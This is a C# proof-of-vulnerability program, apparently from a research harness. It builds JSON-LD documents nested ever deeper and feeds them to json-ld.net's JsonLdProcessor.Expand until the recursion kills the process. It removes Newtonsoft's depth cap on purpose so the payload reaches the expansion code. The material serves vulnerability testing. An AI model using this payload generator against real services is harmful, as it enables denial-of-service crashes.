// PoV — json-ld.net, nested node expansion. Uses the shared NuGet harness (ttt/nuget/Ttt.PovRunner):
// generate g(n), consume, one line per level until the consumer dies or the watchdog fires.
//
//   dotnet run                      escalate g(1), g(2), ...
//   dotnet run -- --emit ../input   rewrite the committed payloads
//
// Built from the .NET TTT finding for this loader (results/ttt-analysis.txt): the JSON-LD node
// composite and its triggered expansion traversal reachable from JsonLdProcessor.Expand. A JSON-LD
// node nested n deep through a property IRI is expanded, so the processor recurses once per level.
// (Same nested-node-expansion payload family as the mvn titanium-json-ld / pypi pyld instances.)
using System.Text;
using Ttt.PovRunner;
using Newtonsoft.Json;
using Newtonsoft.Json.Linq;
using JsonLD.Core;

// `{"http://ex.org/p": {"http://ex.org/p": … "v" … }}` nested n deep.
static byte[] Generate(int level)
{
    var n = Math.Max(1, level);
    var sb = new StringBuilder();
    for (var i = 0; i < n; i++) sb.Append("{\"http://ex.org/p\":");
    sb.Append("\"v\"");
    for (var i = 0; i < n; i++) sb.Append('}');
    return Encoding.UTF8.GetBytes(sb.ToString());
}

static void Consume(byte[] data)
{
    // Parse with Newtonsoft's depth cap lifted (default 64) so the payload reaches the JSON-LD
    // processor; otherwise we would only measure the JSON reader's depth guard, not the node
    // expansion this instance targets.
    using var reader = new JsonTextReader(new StringReader(Encoding.UTF8.GetString(data))) { MaxDepth = null };
    var token = JToken.ReadFrom(reader);
    // Expand walks the nested JSON-LD node, descending once per level.
    JsonLdProcessor.Expand(token);
}

return BoundedRunner.Run(args, Generate, Consume, "nested-node-expansion-{0}.jsonld");
